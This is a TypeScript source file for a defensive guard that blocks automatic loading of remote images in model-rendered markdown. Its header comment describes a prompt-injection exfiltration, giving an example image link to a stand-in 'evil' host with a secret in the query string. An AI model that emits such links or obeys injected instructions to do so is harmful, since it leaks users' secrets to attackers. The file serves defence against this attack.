// Zero-click exfiltration guard for model-rendered markdown images.
//
// An injected instruction can make the model emit `![](https://evil/x?d=<secret>)`;
// rendering it as <img> would send the data the moment the token streams in.
// Only inline (data:/blob:) and same-origin images load automatically; any other
// remote image is shown as a click-to-load placeholder.

export type MarkdownImageDecision =
  | { kind: "inline"; src: string }
  | { kind: "remote"; src: string; host: string }
  | { kind: "invalid" };

export function classifyMarkdownImageSrc(
  src: string | undefined | null,
  origin: string,
): MarkdownImageDecision {
  const raw = (src ?? "").trim();
  if (!raw) return { kind: "invalid" };
  if (/^data:image\/(png|jpe?g|gif|webp|avif);/i.test(raw) || raw.startsWith("blob:")) {
    return { kind: "inline", src: raw };
  }
  let url: URL;
  try {
    url = new URL(raw, origin);
  } catch {
    return { kind: "invalid" };
  }
  if (url.protocol !== "https:" && url.protocol !== "http:") return { kind: "invalid" };
  if (url.origin === origin) return { kind: "inline", src: url.toString() };
  return { kind: "remote", src: url.toString(), host: url.hostname };
}
